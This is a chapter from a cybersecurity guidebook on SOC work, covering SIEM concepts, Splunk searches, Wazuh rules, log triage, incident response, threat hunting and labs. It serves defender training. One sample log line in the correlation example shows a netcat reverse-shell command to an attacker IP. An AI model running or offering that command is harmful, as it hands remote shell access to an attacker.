# Chapter 11: Blue Team / SOC

**Cybersecurity Guide Book | Roadmap step 11 of 12** | Author: [ashihh07](https://github.com/ashihh07)

[Back to roadmap](../README.md) | [Previous: Chapter 10 Cloud Security](../10-cloud-security/README.md) | [Download the PDF version](Chapter-11-Blue-Team-SOC.pdf)

> Every chapter so far has ended with a "defender view" box. This chapter is that box, made into a full-time job.

---

## About this chapter

Ten chapters have each built one piece of the picture an analyst needs: packets, hosts, code, the web, exposure, risk, exploitation, traffic, the cloud. A **SOC (Security Operations Center) analyst** does not get to pick which piece shows up in an alert. This chapter is about pulling it all into one seat: a SIEM full of logs, an incident that needs a decision, and a hunch worth chasing before it becomes an incident.

The roadmap lists four items:

- **SIEM (Splunk, Wazuh):** collecting and searching logs from everywhere at once.
- **Log analysis:** turning raw lines into a story, at scale.
- **Incident response:** a repeatable process for when something is actually wrong.
- **Threat hunting:** looking for trouble before an alert tells you it exists.

### How each topic is built

- **Concept**: what it is and why it exists.
- **Attacker view**: what the SOC is up against, and why it works the way it does.
- **Defender view**: the actual day-to-day of the job.
- **Labs**: build a small SIEM, feed it real logs, and use it.

### Contents

| # | Section | Roadmap item covered |
|---|---------|----------------------|
| 1 | [What a SOC actually does](#1-what-a-soc-actually-does) | Orientation |
| 2 | [SIEM concepts](#2-siem-concepts) | SIEM |
| 3 | [Splunk](#3-splunk) | SIEM (Splunk) |
| 4 | [Wazuh](#4-wazuh) | SIEM (Wazuh) |
| 5 | [Log analysis at scale](#5-log-analysis-at-scale) | Log Analysis |
| 6 | [Incident response](#6-incident-response) | Incident Response |
| 7 | [Threat hunting](#7-threat-hunting) | Threat Hunting |
| 8 | [Hands-on labs](#8-hands-on-labs) | Practice for all of the above |
| 9 | [Quick revision sheet](#9-quick-revision-sheet) | Tables and commands |
| 10 | [Self-check quiz and answers](#10-self-check-quiz) | Test yourself |

> [!WARNING]
> **Ground rule for every lab in this book**
> - Build your SIEM lab on your own host-only network from earlier chapters, and only ever feed it logs from systems you own.
> - A SIEM holds everything: credentials in logs, personal data, internal hostnames. Treat a lab SIEM the same way you would a production one, and never publish real log data to a public repository.
> - If you simulate an "incident" for practice, write "LAB EXERCISE" at the top of any report you produce, so it is never mistaken for a real one later.

---

## 1. What a SOC actually does

### Concept

A **Security Operations Center (SOC)** is the team (and the room, physical or virtual) responsible for continuously monitoring an organisation's systems, deciding which alerts matter, and responding when something really is wrong. Structured SOCs are usually organised into **tiers**:

| Tier | Typical role | Typical day |
|------|--------------|-------------|
| **Tier 1** | Triage | Review incoming alerts, close obvious false positives, escalate the rest with notes |
| **Tier 2** | Investigation | Dig into escalated alerts, correlate across logs (Chapters 2, 4, 6, 9), confirm or dismiss |
| **Tier 3** | Deep response / threat hunting | Lead incident response, hunt proactively (section 7), tune detections |
| **SOC Manager** | Runs the operation | Staffing, process, metrics, reporting to leadership |

Entry-level SOC Analyst roles sit at Tier 1, and the skills that get you there, fast and accurate triage, are exactly what this chapter builds.

### The data problem

A mid-sized organisation can generate **millions of log lines a day**: firewalls, servers, endpoints, cloud APIs (Chapter 10), applications. No human reads that directly. A SOC exists to solve one problem: **turn an unreadable flood of logs into a short, accurate list of things a human needs to look at.**

```text
Millions of log lines  --[SIEM: collect, normalise, correlate, rule-match]-->  A handful of alerts
                                                                                        |
                                                                                        v
                                                                        Tier 1 triage: real or noise?
```

### The 2026 context: AI in the SOC

Most modern SIEM and XDR platforms now ship AI-assisted features: automatic alert summarisation, suggested triage steps, and natural-language search. These speed up Tier 1 work but do not replace it. The analyst still owns the decision, and still needs to understand *why* an alert fired well enough to catch a wrong AI summary. Treat AI assistance in a SIEM the way you would treat a junior colleague's first draft: useful, fast, and always checked.

> [!TIP]
> **Defender view**
> - The single most valuable Tier 1 skill is not knowing every attack by name. It is **being able to quickly gather the context** (host, user, time, what else happened nearby) that turns "this looks weird" into "this is explainable" or "this needs escalation."

---

## 2. SIEM concepts

### Concept

A **SIEM (Security Information and Event Management)** system collects logs from many sources, normalises them into a common structure, correlates events across sources, and raises alerts when a pattern matches a rule. It is the direct descendant of every `grep`/`awk` log search from Chapters 2, 4 and 6, done centrally and at scale.

### The pipeline

| Stage | What happens | Chapter you already did this in, manually |
|-------|---------------|----------------------------------------------|
| **Collection** | Agents or forwarders ship logs from hosts, firewalls, cloud APIs | Reading `/var/log/auth.log` directly (Chapter 2) |
| **Normalisation / parsing** | Different log formats are mapped to common fields (`src_ip`, `user`, `event_type`) | Writing a regex in Chapter 3 to extract an IP from a line |
| **Indexing / storage** | Parsed events are stored for fast search | n/a — raw grep has no index |
| **Correlation** | Rules combine events across sources/time ("5 failed logins then 1 success") | The `awk`/`sort`/`uniq -c` pipelines in Chapters 2, 4 and 6 |
| **Alerting** | A matched correlation rule raises an alert for a human | The "ALERT" line your Chapter 3 Python script printed |
| **Dashboards / reporting** | Visual summaries for trends and for management | Chapter 7's report, aimed at live data instead of a point-in-time scan |

### Sources a SIEM typically ingests

Almost everything this book has already taught you to read by hand: Chapter 1's network flow data, Chapter 2's host logs and auth logs, Chapter 4's web server access logs, Chapter 6's IDS alerts, Chapter 9's Suricata/Zeek output, and Chapter 10's CloudTrail/Activity Log events. A SIEM's value is entirely in how well it brings **all of these together** so one event can be matched against another from a completely different system.

### SIEM vs IDS/IPS vs XDR

| Tool | Scope | Chapter |
|------|-------|---------|
| **IDS/IPS** (Snort, Suricata) | Watches network traffic for known patterns | Chapter 9 |
| **SIEM** (Splunk, Wazuh, and others) | Collects and correlates logs from **everything**, including IDS/IPS alerts themselves | This chapter |
| **XDR** (Extended Detection and Response) | A newer category: combines SIEM-style correlation with built-in endpoint detection and, often, automated response actions | Increasingly how SIEM products are marketed; Wazuh (section 4) describes itself this way |

The lines between these categories blur in real products, but the underlying idea, **collect broadly, correlate, alert on what matters**, stays the same.

> [!CAUTION]
> **Attacker view**
> - Attackers who know an organisation runs a SIEM actively try to **generate noise** (many low-value alerts) to bury the one alert that matters, or to disable/degrade logging on a compromised host before an analyst notices (Chapter 2's "a missing or truncated history file is itself an alert," at SIEM scale).
> - Living-off-the-land techniques (using legitimate admin tools like PowerShell instead of custom malware) are partly a response to detection: activity that looks like normal administration generates fewer, weaker signals.

> [!TIP]
> **Defender view**
> - A SIEM is only as good as what feeds it and how well those feeds are tuned. "We bought a SIEM" without tuned correlation rules and reviewed alerts is Chapter 7's "a scan nobody reads" problem, at a much larger scale.
> - **Alert fatigue is a real, named problem**: analysts who see hundreds of low-value alerts a day start reflexively dismissing them, including the rare real one. Reducing false positives is as important as catching true positives.

---

## 3. Splunk

### Concept

**Splunk** is one of the most widely deployed commercial SIEM platforms, built around its own query language, **SPL (Search Processing Language)**.

### Splunk Free, for learning

Splunk's free license lets you run a full, standalone instance with a real but limited data cap:

| Limit | Detail |
|-------|--------|
| **Daily ingest** | 500 MB per day |
| **Violations** | Exceeding the cap is a warning, not an instant cutoff. **3 warnings within a rolling 30 days blocks search** until they age out |
| **Scope** | Standalone, single-instance only; no clustering |
| **Missing features** | No authentication (you are always the admin user), **no scheduled searches or alerting**, no report acceleration |
| **Expiry** | Does not expire |

500MB/day sounds small, but for a personal lab generating logs from a handful of VMs, it is normally plenty. The missing alerting feature means Splunk Free is a genuinely excellent tool for **learning search and investigation**, but you will need Wazuh (section 4) or a trial license to practise building live, scheduled alerts.

```bash
# Typical install on a Linux lab VM (download the .deb from splunk.com first)
sudo dpkg -i splunk-*.deb
sudo /opt/splunk/bin/splunk start --accept-license
# Web interface: https://localhost:8000
```

### SPL basics

```spl
index=main sourcetype=linux_secure "Failed password"
| stats count by src_ip
| sort -count
```

| Part | Meaning |
|------|---------|
| `index=main` | Search only this index (a named bucket of data) |
| `sourcetype=linux_secure` | Only events Splunk has classified as this log type |
| `"Failed password"` | A plain text match, exactly like Chapter 2's `grep` |
| `\| stats count by src_ip` | Pipe the results into a stats command: count events, grouped by `src_ip` |
| `\| sort -count` | Sort descending by count |

This single line **is** Chapter 2's `grep "Failed password" /var/log/auth.log | awk '{print $(NF-3)}' | sort | uniq -c | sort -nr`, written in SPL instead of a shell pipeline. If you can write that `awk` pipeline, you can already think in SPL; only the syntax is new.

```spl
# Add a simple threshold, the same idea as Chapter 3's failed_ssh.py alert
index=main sourcetype=linux_secure "Failed password"
| stats count by src_ip
| where count > 5

# Correlate across two different log types: failed logins followed by a success, same source
index=main sourcetype=linux_secure ("Failed password" OR "Accepted password")
| transaction src_ip maxspan=5m
| search "Failed password" AND "Accepted password"
```

### Dashboards

Any saved search can become a dashboard panel (Format > visualize as a chart, then "Add to Dashboard"), turning the Chapter 7-style "top five findings" into something that updates live instead of being written once.

> [!TIP]
> **Defender view**
> - SPL rewards starting narrow (a specific index and sourcetype) and widening only if needed, exactly like Chapter 6's web scan: broad, slow searches across huge time ranges are the SIEM equivalent of an unscoped `nmap -p-`.
> - Save every useful search. A SOC's accumulated library of saved searches is often more valuable than any single tool feature.

---

## 4. Wazuh

### Concept

**Wazuh** is a free, open-source security platform that combines **host-based intrusion detection (HIDS)**, log analysis, file integrity monitoring, and SIEM-style correlation, increasingly marketed as **XDR**. Unlike Splunk, which is primarily a search platform you feed with any log source, Wazuh ships with its **own lightweight agent** that runs on each monitored host and reports back on its own.

### Architecture

| Component | Role |
|-----------|------|
| **Wazuh agent** | Installed on each monitored endpoint; watches logs, files and configuration, and reports to the server |
| **Wazuh server (manager)** | Receives agent data, applies detection rules, enriches events |
| **Wazuh indexer** | Stores and indexes processed alerts and events for search (built on OpenSearch) |
| **Wazuh dashboard** | The web interface for searching, visualising and managing all of the above |

All four can run on one machine for a lab ("all-in-one" deployment), which is exactly what the labs in this chapter use.

```bash
# All-in-one install (check documentation.wazuh.com for the current installer script and options)
curl -sO https://packages.wazuh.com/4.x/wazuh-install.sh
sudo bash ./wazuh-install.sh -a
# prints the generated admin password; dashboard at https://<server-ip>
```

### Core Wazuh capabilities, mapped to earlier chapters

| Wazuh feature | What it does | Chapter parallel |
|---------------|----------------|---------------------|
| **Log data collection** | Agents forward OS, application and service logs | Centralising everything Chapters 2, 4 and 6 taught you to read by hand |
| **File Integrity Monitoring (FIM)** | Alerts when watched files/directories change | Chapter 2's "watch `/etc` for unexpected changes" |
| **Security Configuration Assessment (SCA)** | Audits hosts against hardening benchmarks (CIS and others) | Chapter 2's permissions and hardening checklist, automated |
| **Vulnerability detection** | Matches installed package versions against known CVEs | Chapter 7's authenticated vulnerability scanning, continuous |
| **Active response** | Can automatically take an action (such as blocking an IP) when a rule fires | The "IPS" half of Chapter 9's IDS/IPS distinction |
| **MITRE ATT&CK mapping** | Many built-in rules are tagged with ATT&CK technique IDs | Chapters 6 and 8's ATT&CK references, now built into alert metadata |

### Writing a custom detection rule

Wazuh's rules are XML, matching on fields decoded from incoming logs. A simplified example for repeated SSH failures (conceptually the same correlation as the Splunk search in section 3):

```xml
<rule id="100010" level="10" frequency="5" timeframe="60">
  <if_matched_sid>5716</if_matched_sid>
  <same_source_ip />
  <description>Multiple SSH authentication failures from the same source in 60 seconds</description>
  <mitre>
    <id>T1110</id>
  </mitre>
</rule>
```

`5716` is a built-in rule ID for an SSH authentication failure; this custom rule triggers when the **same** underlying rule fires 5 times from the same source IP within 60 seconds, which is the exact same idea as Chapter 9's Suricata `threshold` option, just written for Wazuh's rule engine.

> [!CAUTION]
> **Attacker view**
> - Host-based agents like Wazuh's see activity that a purely network-based tool (Chapter 9's IDS/IPS) cannot: local file changes, process activity, configuration drift. Attackers who disable or tamper with the agent itself (Chapter 2's "a missing history file is itself an alert") are trying to blind exactly this layer.
> - FIM and SCA findings reveal exactly the kind of configuration drift (Chapter 2's `chmod 777`, Chapter 10's wildcard IAM policy) that attackers rely on.

> [!TIP]
> **Defender view**
> - Wazuh's free, self-hosted nature makes it an excellent lab and small-organisation SIEM, and a genuinely strong portfolio project: deploying it, writing a custom rule, and showing a triggered alert is concrete, demonstrable SOC work.
> - Tag your own custom rules with MITRE ATT&CK IDs from the start (as in the example above). It makes every alert immediately explainable in the language the rest of the security industry uses.

---

## 5. Log analysis at scale

### Concept

Whether the tool is a shell pipeline, Splunk, or Wazuh, **log analysis** is the same three questions, over and over: what is normal, what is different, and does the difference matter? Chapter 9's baselining idea (section 4 of that chapter) applies to every kind of log, not just packet captures.

### A repeatable triage approach

| Step | Question | Example |
|------|----------|----------|
| **1. What fired, and why?** | Read the raw matched event, not just the alert title | "Multiple SSH auth failures" — but from which IP, to which account? |
| **2. Is this normal for this asset?** | Compare to the asset's own baseline, not a generic one | Does this server normally see SSH attempts at all? |
| **3. What happened immediately before and after?** | Pivot in time around the alert, across *other* log sources | Did a successful login follow the failures (Chapter 6's brute-force pattern)? Any new process (Chapter 2) right after? |
| **4. Who else is involved?** | Pivot on the IP, user or host to find related events anywhere else in the SIEM | Has this source IP touched any other host in the last 24 hours? |
| **5. Decide** | Close as false positive (with a one-line reason), escalate with evidence, or declare an incident | Chapter 7's true/false positive discipline, applied to a live alert instead of a scan finding |

### Correlation in practice

A single event is rarely the whole story. The value of a SIEM is seeing, in one search, things that would otherwise sit in three unrelated log files:

```text
10:15:02  auth.log (Chapter 2)         Failed password for root from 203.0.113.50
10:15:04  auth.log (Chapter 2)         Failed password for root from 203.0.113.50   (x8 more)
10:15:41  auth.log (Chapter 2)         Accepted password for root from 203.0.113.50
10:15:55  process list (Chapter 2)     New process: nc -e /bin/bash 203.0.113.50 4444
10:16:03  CloudTrail (Chapter 10)      New IAM access key created by user "root"
```

Read individually, each line is mildly interesting at worst. Read **together, in order**, it is a complete compromise story: brute force, successful login, a reverse shell, and privilege/persistence action in the cloud account. This is exactly why normalisation and correlation (section 2) matter more than any single clever search.

> [!TIP]
> **Defender view**
> - Build your own small library of "if X then check Y" habits: a login success always deserves a quick look at what immediately preceded it; a new outbound connection always deserves a quick look at the process that opened it (Chapter 2).
> - Write down **why** you closed something as a false positive, not just that you did. Six months later, a pattern in your own "false positive" notes is often itself a finding.

---

## 6. Incident response

### Concept

**Incident response (IR)** is the structured process for handling a confirmed (or strongly suspected) security incident, from first detection to lessons learned. The most widely referenced structure comes from **NIST SP 800-61**:

```text
1. Preparation  ->  2. Detection & Analysis  ->  3. Containment, Eradication & Recovery  ->  4. Post-Incident Activity
        ^                                                                                              |
        +----------------------------------------------------------------------------------------------+
```

### The phases, with what each actually involves

| Phase | Goal | Typical actions |
|-------|------|------------------|
| **1. Preparation** | Be ready before anything happens | IR plan written, contacts listed, tools (Chapters 2, 6, 9) ready, backups tested, staff trained |
| **2. Detection and Analysis** | Confirm it is real, scope it | Section 5's triage, log correlation, determine affected hosts/accounts/data |
| **3. Containment** | Stop it from getting worse, without destroying evidence | Isolate a host from the network (not necessarily power it off), disable a compromised account, block an IP |
| **3. Eradication** | Remove the cause | Remove malware/persistence (Chapter 8's cron/SUID/`authorized_keys` spots), patch the vulnerability (Chapter 7) |
| **3. Recovery** | Return to normal, safely | Restore from known-clean backups, re-scan (Chapter 7) before reconnecting, monitor closely afterward |
| **4. Post-Incident Activity** | Learn, and prevent repeats | A blameless post-incident review, updated detections, updated runbooks |

### Containment: a critical distinction

**Containment is not the same as cleanup.** Pulling a compromised host's network cable (or disabling its switch port) stops an attacker's access immediately, while preserving the exact state of the system for investigation. **Powering it off** destroys the contents of memory, which can hold the only copy of an attacker's in-memory tooling, encryption keys, or network connections, exactly the kind of volatile evidence a real investigation needs.

```text
Order of volatility (most to least volatile - collect before it disappears, if forensics matter):
  1. CPU registers, cache
  2. RAM (running processes, network connections, in-memory malware)   <- Chapter 2's `ps`, `ss`, `/proc`
  3. Network state (active connections, routing tables)
  4. Running processes
  5. Disk
  6. Logs on remote systems / backups
  7. Physical configuration, network topology
```

### A simple incident timeline (tying the chapters together)

```text
T+0:00   Wazuh/Splunk alert: brute force pattern matched (sections 3-4)
T+0:05   Analyst triage (section 5): confirms failed-then-success pattern, escalates
T+0:15   Tier 2 confirms: new process spawned right after login (Chapter 2's process tree)
T+0:20   Containment: host isolated from network, NOT powered off
T+0:25   Evidence: RAM and process list captured, auth.log and the relevant pcap (Chapter 9) preserved
T+1:00   Eradication: persistence found and removed (Chapter 8's cron/SSH key patterns)
T+2:00   Recovery: host rebuilt from a known-clean image, re-scanned (Chapter 7) before reconnecting
T+1 week Post-incident review: write a new Wazuh/Suricata rule for the exact pattern that started this
```

### Writing it up

An incident report borrows directly from Chapter 7's finding format, applied to a timeline instead of a single finding: what happened, when, how it was detected, what was affected, what was done, and what changes afterward. **Chain of custody** (who handled evidence, when, and how) matters if the incident could ever lead to legal or HR action.

> [!CAUTION]
> **Attacker view**
> - Fast, aggressive attackers specifically try to complete damaging actions (encryption, exfiltration, destruction) **before** containment is possible, which is exactly why detection speed (sections 2-5) matters as much as the response process itself.
> - Attackers who suspect they have been detected sometimes accelerate destructive actions deliberately, which is one reason containment should happen as quickly and quietly as the situation allows.

> [!TIP]
> **Defender view**
> - **Practise this before you need it.** A tabletop exercise (talking through a fictional incident step by step as a team, with no real systems touched) is cheap, repeatable, and reveals gaps in a plan long before a real incident does.
> - Preparation is the phase most often skipped and most responsible for a bad outcome when it is. An IR plan nobody has read is barely better than no plan.

---

## 7. Threat hunting

### Concept

**Threat hunting** is proactively searching for signs of compromise that existing alerts have **not** caught, starting from a hypothesis rather than an alert. It is the deliberate answer to the limits of signature-based detection (Chapter 9): if a technique is designed to avoid triggering an alert, only a human looking for it will find it.

### Where a hypothesis comes from

| Source | Example |
|--------|----------|
| **Threat intelligence** | "A new campaign uses this specific persistence technique" |
| **MITRE ATT&CK** | "We have never specifically checked for T1053 (Scheduled Task/Job) abuse" |
| **An anomaly noticed in passing** | "Why does this one server have three times its normal outbound traffic?" |
| **Gaps in existing detections** | "Our rules cover brute force, but nothing yet covers slow, low-and-slow password spraying" |
| **A past incident** | "Let's check if this technique from last year's incident has reappeared anywhere else" |

### A hunt, worked through

**Hypothesis:** "An attacker may be using a scheduled task for persistence that our current rules don't specifically flag" (directly building on Chapter 2's and Chapter 8's cron/persistence sections).

```text
1. Scope: which hosts matter most for this hunt? (internet-facing servers first)
2. Data: pull scheduled task/cron creation events for those hosts over the last 30 days
3. Baseline: what does a NORMAL new cron entry look like on these hosts? (who creates them, how often)
4. Look for outliers: entries created by unusual accounts, at unusual hours, running unusual commands
5. Investigate any outlier found, using section 5's triage steps
6. Document the hunt, whatever the outcome: "checked for X, found nothing" is still valuable, recorded evidence
7. If something is found: this becomes an incident (section 6). If not: write a new detection rule
   so the NEXT occurrence of this exact pattern raises an alert automatically
```

```spl
# A Splunk starting point for the hunt above
index=main sourcetype=linux_cron OR sourcetype=linux_audit "crontab"
| stats count by user, host
| sort -count
```

### The hunt's real output

A hunt that finds nothing is not a failure. Its two real deliverables are:

1. **Documented coverage**: proof that this specific technique was checked for, and when, which matters for compliance and for avoiding duplicate work later.
2. **A new detection rule**, whenever possible, so the hypothesis that took a human hours to check manually now triggers an alert automatically in seconds, next time. This is how a SOC's detection library grows over time, and it is the single clearest link between Chapters 9 and 11: a good hunt often ends by writing exactly the kind of Suricata or Wazuh rule shown earlier in this chapter.

> [!TIP]
> **Defender view**
> - Threat hunting is where the earlier chapters' attacker-view boxes become directly useful to a defender: knowing precisely how Chapter 8's privilege escalation or Chapter 2's persistence techniques actually work is what lets you write a specific, accurate hunting hypothesis instead of a vague one.
> - Hunting and incident response feed each other in both directions: a past incident gives you hunting hypotheses, and a successful hunt can turn into writing the detection rule that catches the next one before it becomes an incident at all.

---

## 8. Hands-on labs

Build and use this on your own host-only lab network. Every log, alert and "incident" here is simulated on systems you own.

### Lab 1: Install Splunk Free and ingest your own logs

```bash
sudo dpkg -i splunk-*.deb
sudo /opt/splunk/bin/splunk start --accept-license
```

In the web interface, add a data input monitoring `/var/log/auth.log` (or forward it from another lab VM). Generate some failed SSH logins (Chapter 2's lab).

**Goal:** the `stats count by src_ip` search from [section 3](#3-splunk) returns your own failed-login attempts, sorted correctly.

### Lab 2: Build a Splunk correlation search

Write and test the two-event correlation search from section 3 (failed logins followed by a success, same source, within 5 minutes). Generate matching traffic (several failures, then a real successful login) to confirm it fires.

**Goal:** the search returns a result only when both conditions are true, and returns nothing when you only generate failures with no success.

### Lab 3: Install Wazuh all-in-one

```bash
curl -sO https://packages.wazuh.com/4.x/wazuh-install.sh
sudo bash ./wazuh-install.sh -a
```

Enrol at least one additional agent (another lab VM) as in the documentation's agent installation steps.

**Goal:** both the server and the agent host appear and show as active in the Wazuh dashboard.

### Lab 4: Trigger and read a built-in Wazuh alert

On an agent host, generate several failed SSH logins (same as Lab 1). In the Wazuh dashboard, find the resulting alert.

**Goal:** identify the rule ID that fired, its MITRE ATT&CK tag if shown, and the exact log line that triggered it.

### Lab 5: Write a custom Wazuh rule

Adapt the example XML rule from [section 4](#4-wazuh) and add it to your manager's custom rules file. Restart the manager, then regenerate the matching traffic.

**Goal:** your custom rule fires (visible by its custom rule ID in the dashboard), and you can explain in one sentence what makes it different from the built-in rule it is based on.

### Lab 6: File Integrity Monitoring

Configure Wazuh's FIM to watch `/etc` on an agent host (Chapter 2's sensitive directory). Edit a file in `/etc` directly on that host.

**Goal:** a FIM alert appears showing exactly which file changed and when, within a few minutes.

### Lab 7: Run a mini incident response exercise

Pick one earlier lab that produced clear evidence of compromise (for example, Chapter 8's Metasploitable exploitation, or Chapter 6's scan). Using the NIST phases from [section 6](#6-incident-response), write a one-page incident report: detection (what alert or evidence started it), analysis (what you confirmed and how), containment/eradication/recovery (what you would do, even if simulated), and one lesson learned. Mark it clearly as a lab exercise.

**Goal:** a report that maps cleanly onto the four NIST phases, using your own earlier lab's evidence.

### Lab 8: Run a small threat hunt

Pick one hypothesis from this chapter's list (or your own), based on a technique from an earlier chapter (persistence, privilege escalation, a specific log source you have not yet checked). Using Splunk or Wazuh, follow the seven-step hunt process from [section 7](#7-threat-hunting).

**Goal:** a short write-up with your hypothesis, what you searched, what you found (even if "nothing"), and, if nothing was found, the new detection rule you would write so this gap is covered automatically next time.

> [!NOTE]
> **Next step on TryHackMe:** work through a SOC Level 1 learning path if one is available, including its SIEM and log analysis rooms, and a dedicated Wazuh or Splunk room. Write each one up with your own queries and findings, exactly as in every earlier chapter.

---

## 9. Quick revision sheet

### The concepts

| Term | One line |
|------|----------|
| **SIEM** | Collects, normalises and correlates logs from everywhere, and alerts on matches |
| **SOC tiers** | Tier 1 triage, Tier 2 investigation, Tier 3 deep response/hunting |
| **SPL** | Splunk's search language; think of it as `awk`/`grep` pipelines with search syntax |
| **Wazuh** | Free, agent-based SIEM/XDR: log collection, FIM, SCA, vulnerability detection, active response |
| **FIM** | File Integrity Monitoring: alerts on changes to watched files |
| **IR (NIST 800-61)** | Preparation, Detection & Analysis, Containment/Eradication/Recovery, Post-Incident Activity |
| **Order of volatility** | Collect the most fragile evidence (RAM, connections) before the least fragile (disk, backups) |
| **Threat hunting** | Hypothesis-driven search for what existing alerts have not caught |

### Commands and snippets

| Task | Tool | Example |
|------|------|---------|
| **Search by field and count** | Splunk SPL | `index=main "Failed password" \| stats count by src_ip` |
| **Threshold a search** | Splunk SPL | `\| where count > 5` |
| **Correlate two event types** | Splunk SPL | `\| transaction src_ip maxspan=5m` |
| **Install Wazuh all-in-one** | Bash | `sudo bash wazuh-install.sh -a` |
| **Custom detection rule** | Wazuh XML | `<rule id="..." frequency="5" timeframe="60">` |

### One-line summaries

- **A SIEM is Chapters 2, 4, 6, 9 and 10's logs, centralised, normalised and correlated.**
- **Splunk Free is for learning search; it cannot alert on its own.** Wazuh is free, agent-based, and can.
- **Triage is five questions, every time:** what fired, is it normal here, what's around it in time, who else is involved, and what's the decision.
- **Containment is not cleanup**, and powering off a host can destroy the evidence you need most.
- **A hunt that finds nothing still produces documented coverage and, ideally, a new detection rule.**

---

## 10. Self-check quiz

Answer without looking back, then open the key.

1. What is the main job of Tier 1 in a SOC?
2. In the SIEM pipeline, what does "normalisation" actually do?
3. Name two features missing from the Splunk Free license that a production SOC would need.
4. In SPL, what does `| stats count by src_ip` do?
5. Name three things Wazuh's agent-based approach can see that a purely network-based IDS (Chapter 9) cannot.
6. Why is powering off a compromised host during containment often the wrong first move?
7. List the four NIST SP 800-61 incident response phases in order.
8. What is the key difference between threat hunting and simply reviewing SIEM alerts?
9. If a threat hunt finds nothing, has it failed? Explain.
10. A Wazuh FIM alert fires for a change to `/etc/passwd` on a production server at 3 a.m., when no maintenance was scheduled. Using this chapter's triage steps, what are your first two questions?

<details>
<summary>Show answer key</summary>

1. Reviewing incoming alerts, closing obvious false positives, and escalating the rest with useful notes for Tier 2.
2. It maps different log formats and field names into a common structure (such as always having a `src_ip` field), so events from completely different systems can be searched and correlated together.
3. Any two of: authentication (multi-user access), scheduled searches/alerting, report acceleration, clustering/multi-instance deployment.
4. It counts the matching events, grouped separately for each distinct value of `src_ip`, the SPL equivalent of `sort | uniq -c` grouped by that field.
5. Any three of: local file changes (FIM), configuration/hardening drift (SCA), installed package versions for vulnerability detection, local process and log activity on the host itself.
6. It destroys the contents of RAM, which can hold the only copy of volatile evidence such as running attacker tooling, encryption keys, or active network connections; isolating the host from the network instead preserves this while still stopping further access.
7. Preparation; Detection and Analysis; Containment, Eradication and Recovery; Post-Incident Activity.
8. Threat hunting starts from a hypothesis and actively searches for a specific technique or pattern that existing alerts and rules have not been built to catch, rather than reacting to an alert that has already fired.
9. No. It produces documented coverage (proof that this specific technique was checked for and when) and, ideally, a new detection rule so the same pattern is caught automatically in the future, both of which are genuinely valuable outcomes.
10. Is this change expected (was there in fact unscheduled but legitimate maintenance, or a known account making the change), and what else happened on this host immediately before and after the change (new logins, new processes), following section 5's triage steps before deciding whether to escalate.

</details>

---

## What comes next

**Chapter 12: Advanced Topics.** You now hold a defender's full seat: collection, correlation, response and hunting. The final chapter looks at what sits beyond day-to-day SOC work: malware analysis, digital forensics, threat intelligence, and the Red Team / Purple Team roles this book has referenced since Chapter 8.

[Back to roadmap](../README.md) | [Previous: Chapter 10 Cloud Security](../10-cloud-security/README.md) | [Download the PDF version](Chapter-11-Blue-Team-SOC.pdf)
